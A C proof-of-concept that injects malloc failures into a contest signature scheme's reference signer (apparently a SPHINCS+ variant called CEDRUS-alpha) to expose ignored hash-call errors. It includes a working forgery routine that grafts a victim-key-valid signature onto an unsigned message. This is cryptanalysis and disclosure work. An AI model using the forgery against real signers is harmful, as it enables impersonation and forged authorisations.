/* sign-04 (CEDRUS-alpha): at SPX_N > 32 (384f/s, 512f/s) thash and prf_addr call the contest pseudoXOF and
 * drop its status (thash_sm3_simple.c:23-30, hash_sm3.c:32-39). One failed pseudoXOF allocation while the
 * signer builds a layer D-2 subtree leaves a stale node; crypto_sign_signature returns 0 with a valid signature
 * whose top-layer WOTS key has signed a non-canonical root. With ordinary signatures through the same
 * top-layer key, anyone grafts signatures on new messages (Castelnovi, Martinelli and Prest, PQCrypto 2018).
 * Fault-injection approach as in GitHub issue #306 (Bhabani Sankar Das, with AI assistance).
 *
 * Links the unmodified reference sources with -Wl,--wrap=malloc. While armed, allocation number k inside one
 * crypto_sign_signature call returns NULL (one fault per signature). Each trial runs in a forked child with
 * the DRNG re-seeded to the control's state, so the only difference from the control signature is the fault.
 * The constant-sum WOTS has no counter: the attacker varies its own layer D-2 root through the top node of
 * that layer's authentication path, which it chooses freely, until the root's chain lengths dominate the
 * lowest disclosed ones. Usage: prog NPOS [JOBS]; FORGE=1 also grafts. */
#define _GNU_SOURCE
#include <stdio.h>
#include <stdlib.h>
#include <string.h>
#include <stdint.h>
#include <math.h>
#include <unistd.h>
#include <sys/wait.h>
#include <sys/mman.h>
#include "params.h"
#include "address.h"
#include "hash.h"
#include "thash.h"
#include "wots.h"
#include "utils.h"
#include "fors.h"
#include "api.h"
#include "randombytes.h"
#include "drng.h"
DRNG_ctx drng_algorithm;
extern const unsigned int wots_w[];
void *__real_malloc(size_t);
static volatile int armed = 0, tracing = 0;
static long cnt = 0, fail_at = -1;
static long leafidx[1 << 14]; static long nleaf = 0;
#define LEAFSZ (SPX_N + SPX_ADDR_BYTES + SPX_WOTS_LEN * SPX_N + 4) /* pseudoXOF input copy for the WOTS pk hash */
void *__wrap_malloc(size_t n) {
    if (armed) { long i = cnt++; if (tracing && n == LEAFSZ && nleaf < (1 << 14)) leafidx[nleaf++] = i; if (i == fail_at) return NULL; }
    return __real_malloc(n);
}
static const unsigned char MSG[33] = "CEDRUS-alpha thash fault test 01";
static unsigned char pk[SPX_PK_BYTES], sk[SPX_SK_BYTES];
static void seed(int tag) { unsigned char s[48]; for (int i = 0; i < 48; i++) s[i] = (unsigned char)(tag * 131 + i * 7 + 1); init_random_number(&drng_algorithm, s, 48); }
static int H[SPX_D];
typedef struct { unsigned char root_in[SPX_N], node_d2[SPX_N]; uint32_t leaf, leaf_d2; uint64_t tree_d2;
                 unsigned char wpk[SPX_WOTS_BYTES]; unsigned int x[SPX_WOTS_LEN]; int ok; } top_t;
/* Replays crypto_sign_verify (sign.c) and keeps what the top-layer WOTS key signed, and the layer D-2 node
 * just below that subtree's root on the signing leaf's path. */
static void replay(top_t *T, const unsigned char *sig, const unsigned char *m, size_t mlen) {
    unsigned char mhash[SPX_FORS_MSG_BYTES], wots_pk[SPX_WOTS_BYTES], root[SPX_N], leaf[SPX_N];
    uint64_t tree; uint32_t idx_leaf, wots_addr[8] = {0}, tree_addr[8] = {0}, wots_pk_addr[8] = {0};
    memset(T, 0, sizeof *T);
    set_type(wots_addr, SPX_ADDR_TYPE_WOTS); set_type(tree_addr, SPX_ADDR_TYPE_HASHTREE); set_type(wots_pk_addr, SPX_ADDR_TYPE_WOTSPK);
    hash_message(mhash, &tree, &idx_leaf, sig, pk, m, mlen); sig += SPX_N;
    set_tree_addr(wots_addr, tree); set_keypair_addr(wots_addr, idx_leaf);
    fors_pk_from_sig(root, sig, mhash, pk, wots_addr); sig += SPX_FORS_BYTES;
    for (int i = 0; i < SPX_D; i++) {
        set_layer_addr(tree_addr, i); set_tree_addr(tree_addr, tree); copy_subtree_addr(wots_addr, tree_addr);
        set_keypair_addr(wots_addr, idx_leaf); copy_keypair_addr(wots_pk_addr, wots_addr);
        if (i == SPX_D - 1) { chain_lengths(T->x, root); memcpy(T->root_in, root, SPX_N); T->leaf = idx_leaf; }
        wots_pk_from_sig(wots_pk, sig, root, pk, wots_addr);
        if (i == SPX_D - 1) memcpy(T->wpk, wots_pk, SPX_WOTS_BYTES);
        sig += SPX_WOTS_BYTES;
        thash(leaf, wots_pk, SPX_WOTS_LEN, pk, wots_pk_addr);
        if (i == SPX_D - 2) {
            uint32_t a[8]; memcpy(a, tree_addr, sizeof a);
            compute_root(T->node_d2, leaf, idx_leaf, 0, sig, H[i] - 1, pk, a);
            T->leaf_d2 = idx_leaf; T->tree_d2 = tree;
        }
        compute_root(root, leaf, idx_leaf, 0, sig, H[i], pk, tree_addr);
        sig += H[i] * SPX_N;
        if (i + 1 < SPX_D) { idx_leaf = (tree & ((1 << H[i + 1]) - 1)); tree = tree >> H[i + 1]; }
    }
    T->ok = !memcmp(root, pk + SPX_N, SPX_N);
}
/* Fraction of the constant-sum set (digit sum SPX_WOTS_S) whose digits are all >= mn[j]; the encoding maps
 * 2^(8n) roots onto the first 2^(8n) of the |C_s| ~ 2^(8n + 0.03) vectors, so this is the per-root success
 * probability to within about 2%. */
static double graft_p(const unsigned int *mn) {
    const int S = SPX_WOTS_S; double *dp = calloc(S + 1, sizeof(double)), *nd = calloc(S + 1, sizeof(double)),
        *all = calloc(S + 1, sizeof(double)), *na = calloc(S + 1, sizeof(double)); dp[0] = all[0] = 1;
    for (int j = 0; j < SPX_WOTS_LEN; j++) {
        unsigned w = wots_w[SPX_WOTS_LEN - 1 - j]; memset(nd, 0, (S + 1) * sizeof(double)); memset(na, 0, (S + 1) * sizeof(double));
        for (int s = 0; s <= S; s++) for (unsigned v = 0; v < w && s + (int)v <= S; v++) { na[s + v] += all[s]; if (v >= mn[j]) nd[s + v] += dp[s]; }
        memcpy(dp, nd, (S + 1) * sizeof(double)); memcpy(all, na, (S + 1) * sizeof(double));
    }
    double p = dp[S] / all[S]; free(dp); free(nd); free(all); free(na); return p;
}
static uint32_t top_leaf_of(uint64_t tree) { uint32_t lf = 0; for (int i = 1; i < SPX_D; i++) { lf = tree & ((1u << H[i]) - 1); tree >>= H[i]; } return lf; }
int main(int argc, char **argv) {
    int npos = argc > 1 ? atoi(argv[1]) : 8, jobs = argc > 2 ? atoi(argv[2]) : 2;
    if (npos < 1 || npos > 60) npos = 8; if (jobs < 1) jobs = 1; if (jobs > 64) jobs = 64;
    int nk = SPX_FULL_HEIGHT - SPX_TREE_HEIGHT * SPX_D; for (int j = 0; j < SPX_D; j++) H[j] = j < nk ? SPX_TREE_HEIGHT + 1 : SPX_TREE_HEIGHT;
    static unsigned char ctl[SPX_BYTES]; size_t cl;
    seed(1); if (crypto_sign_keypair(pk, sk)) return 3;
    seed(5); tracing = 1; cnt = 0; armed = 1; int crc = crypto_sign_signature(ctl, &cl, MSG, sizeof MSG, sk); armed = 0; tracing = 0;
    long total = cnt;
    int cv = crc == 0 ? crypto_sign_verify(ctl, cl, MSG, sizeof MSG, pk) : -99;
    top_t C; replay(&C, ctl, MSG, sizeof MSG);
    long first = 0; for (int j = 0; j < SPX_D - 2; j++) first += 1L << H[j];
    long per = 1L << H[SPX_D - 2];
    printf("CEDRUS-alpha n=%d D=%d: control sign allocations=%ld, WOTS leaves seen=%ld (expect %ld), control verify=%d, top WOTS leaf=%u, layer %d signing leaf=%u\n",
           SPX_N, SPX_D, total, nleaf, first + per + (1L << H[SPX_D - 1]), cv, C.leaf, SPX_D - 2, C.leaf_d2);
    if (cv || !C.ok || nleaf != first + per + (1L << H[SPX_D - 1])) { printf("RESULT=SETUP_FAIL\n"); return 1; }
    size_t top_off = SPX_BYTES - (SPX_WOTS_BYTES + H[SPX_D - 1] * SPX_N);
    size_t d2_off = SPX_N + SPX_FORS_BYTES; for (int j = 0; j < SPX_D - 2; j++) d2_off += SPX_WOTS_BYTES + H[j] * SPX_N;
    unsigned int mn[SPX_WOTS_LEN]; memcpy(mn, C.x, sizeof mn);
    struct sh { int rc, vr, crash; long k, lf; unsigned char sig[SPX_BYTES]; } *S = mmap(0, (size_t)npos * sizeof *S, PROT_READ | PROT_WRITE, MAP_SHARED | MAP_ANONYMOUS, -1, 0);
    if (S == MAP_FAILED) return 2;
    /* fault positions: npos leaves of the layer D-2 subtree other than its signing leaf; in each, the
     * allocation 1001 before the leaf's WOTS pk hash, which falls in that leaf's chain computations */
    for (int t = 0; t < npos; t++) {
        long l = (per * (long)t) / npos; if (l == (long)C.leaf_d2) l = (l + 1) % per;
        S[t].lf = l; S[t].k = leafidx[first + l] - 1001; S[t].rc = S[t].vr = -999; S[t].crash = 0;
    }
    for (int t0 = 0; t0 < npos; t0 += jobs) {
        pid_t pids[64]; int nb = 0;
        for (int t = t0; t < npos && t < t0 + jobs; t++) {
            pid_t p = fork();
            if (p == 0) { size_t sl; seed(5); cnt = 0; fail_at = S[t].k; armed = 1; S[t].rc = crypto_sign_signature(S[t].sig, &sl, MSG, sizeof MSG, sk); armed = 0;
                          S[t].vr = S[t].rc == 0 ? crypto_sign_verify(S[t].sig, sl, MSG, sizeof MSG, pk) : -99; _exit(0); }
            pids[nb++] = p;
        }
        for (int b = 0; b < nb; b++) { int st; waitpid(pids[b], &st, 0); if (!WIFEXITED(st)) S[t0 + b].crash = 1; }
    }
    int nvalid = 0;
    static unsigned char tops[64][SPX_WOTS_BYTES]; static unsigned int topx[64][SPX_WOTS_LEN]; int ntops = 0;
    memcpy(tops[0], ctl + top_off, SPX_WOTS_BYTES); memcpy(topx[0], C.x, sizeof C.x); ntops = 1;
    for (int t = 0; t < npos; t++) {
        if (S[t].crash) { printf("k=%ld crash\n", S[t].k); continue; }
        top_t F; replay(&F, S[t].sig, MSG, sizeof MSG);
        int topdiff = memcmp(S[t].sig + top_off, ctl + top_off, SPX_WOTS_BYTES) != 0;
        int sameots = F.leaf == C.leaf && !memcmp(F.wpk, C.wpk, SPX_WOTS_BYTES);
        int rootdiff = memcmp(F.root_in, C.root_in, SPX_N) != 0;
        int hit = S[t].rc == 0 && S[t].vr == 0 && sameots && rootdiff;
        printf("fault k=%ld (layer %d, leaf %ld): sign rc=%d verify=%d top WOTS bytes differ=%d same top WOTS key=%d signed root differs=%d",
               S[t].k, SPX_D - 2, S[t].lf, S[t].rc, S[t].vr, topdiff, sameots, rootdiff);
        if (hit) {
            unsigned int pair[SPX_WOTS_LEN]; for (int i = 0; i < SPX_WOTS_LEN; i++) { pair[i] = F.x[i] < C.x[i] ? F.x[i] : C.x[i]; if (F.x[i] < mn[i]) mn[i] = F.x[i]; }
            nvalid++; memcpy(tops[ntops], S[t].sig + top_off, SPX_WOTS_BYTES); memcpy(topx[ntops], F.x, sizeof F.x); ntops++;
            printf("  VALID+NONCANONICAL graft p(pair)=2^%.1f p(all %d so far)=2^%.1f\n", log2(graft_p(pair)), nvalid + 1, log2(graft_p(mn)));
        } else printf("\n");
    }
    if (getenv("FORGE") && nvalid) {
        /* Grafting: the attacker uses only pk and the published signatures above. Own sk' = (own sk_seed, own
         * sk_prf, victim pk); the candidate signer builds layers 0..D-2 under the victim's PK.seed. Messages are
         * tried (by their digest alone) until the path uses the victim's top-layer leaf. The top auth node of
         * the attacker's layer D-2 block is then varied until the resulting root's chain lengths dominate the
         * lowest disclosed ones; the top-layer WOTS signature is computed forward from the disclosed chain
         * values and the victim's top-layer auth path is copied. */
        static unsigned char skA[SPX_SK_BYTES], sA[SPX_BYTES], forged[SPX_BYTES]; unsigned char m2[33], optrand[SPX_N], R[SPX_N], mh[SPX_FORS_MSG_BYTES]; size_t sl;
        for (int i = 0; i < 2 * SPX_N; i++) skA[i] = (unsigned char)(0xA0 ^ (i * 29));
        memcpy(skA + 2 * SPX_N, pk, SPX_PK_BYTES);
        int tries = 0; uint64_t tr; uint32_t lf0;
        for (;;) { tries++; snprintf((char *)m2, sizeof m2, "attacker message number %08d", tries);
            seed(1000 + tries); randombytes(optrand, SPX_N); gen_message_random(R, skA + SPX_N, optrand, m2, sizeof m2);
            hash_message(mh, &tr, &lf0, R, pk, m2, sizeof m2);
            if (top_leaf_of(tr) == C.leaf) break; }
        seed(1000 + tries); if (crypto_sign_signature(sA, &sl, m2, sizeof m2, skA)) { printf("forge: own signing failed\n"); return 1; }
        top_t A; replay(&A, sA, m2, sizeof m2);
        int pre = crypto_sign_verify(sA, sl, m2, sizeof m2, pk);
        printf("forge: message %d routes through top leaf %u (own signature top leaf %u); own signature verifies under the victim pk before grafting: %s\n",
               tries, C.leaf, A.leaf, pre == 0 ? "yes" : "no");
        if (A.leaf != C.leaf) { printf("forge: routing mismatch\n"); return 1; }
        int hd = H[SPX_D - 2]; uint32_t a[8] = {0};
        set_type(a, SPX_ADDR_TYPE_HASHTREE); set_layer_addr(a, SPX_D - 2); set_tree_addr(a, A.tree_d2);
        set_tree_height(a, hd); set_tree_index(a, A.leaf_d2 >> hd);
        int right = (A.leaf_d2 >> (hd - 1)) & 1;
        unsigned char buf[2 * SPX_N], r[SPX_N], v[SPX_N]; unsigned int x[SPX_WOTS_LEN]; unsigned long long trials = 0; int found = 0;
        for (uint64_t c = 1; c < (1ULL << 32); c++) { trials++;
            memset(v, 0x5C, SPX_N); ull_to_bytes(v, 8, c);
            if (right) { memcpy(buf, v, SPX_N); memcpy(buf + SPX_N, A.node_d2, SPX_N); } else { memcpy(buf, A.node_d2, SPX_N); memcpy(buf + SPX_N, v, SPX_N); }
            thash(r, buf, 2, pk, a);
            chain_lengths(x, r);
            int ok = 1; for (int i = 0; i < SPX_WOTS_LEN; i++) if (x[i] < mn[i]) { ok = 0; break; }
            if (ok) { found = 1; break; } }
        if (!found) { printf("forge: no root found\nRESULT=OK (forgery not completed)\n"); return 0; }
        printf("forge: own layer %d root dominating the disclosed chain values found after %llu trials (2^%.1f)\n", SPX_D - 2, trials, log2((double)trials));
        memcpy(forged, sA, SPX_BYTES);
        memcpy(forged + d2_off + SPX_WOTS_BYTES + (size_t)(hd - 1) * SPX_N, v, SPX_N);
        uint32_t w[8] = {0}; set_type(w, SPX_ADDR_TYPE_WOTS); set_layer_addr(w, SPX_D - 1); set_tree_addr(w, 0); set_keypair_addr(w, C.leaf);
        for (int i = 0; i < SPX_WOTS_LEN; i++) {
            int j = 0; while (topx[j][i] != mn[i]) j++;
            unsigned char cv2[SPX_N]; memcpy(cv2, tops[j] + i * SPX_N, SPX_N); set_chain_addr(w, i);
            for (unsigned k = mn[i]; k < x[i]; k++) { set_hash_addr(w, k); thash(cv2, cv2, 1, pk, w); }
            memcpy(forged + top_off + i * SPX_N, cv2, SPX_N); }
        memcpy(forged + top_off + SPX_WOTS_BYTES, ctl + top_off + SPX_WOTS_BYTES, H[SPX_D - 1] * SPX_N); /* victim auth path */
        int fv = crypto_sign_verify(forged, SPX_BYTES, m2, sizeof m2, pk);
        int fo = crypto_sign_verify(forged, SPX_BYTES, MSG, sizeof MSG, pk);
        printf("forge: grafted signature on \"%s\" (never signed by the victim) verifies under the victim pk: %s; same bytes on the victim's message: %s\n",
               m2, fv == 0 ? "ACCEPT" : "reject", fo == 0 ? "ACCEPT" : "reject");
        if (fv == 0 && pre != 0 && fo != 0) printf("FORGERY=OK\n");
    }
    printf("RESULT=%s (%d of %d faults gave a valid signature over a non-canonical root)\n", nvalid ? "OK" : "NONE", nvalid, npos);
    return nvalid ? 0 : 1;
}
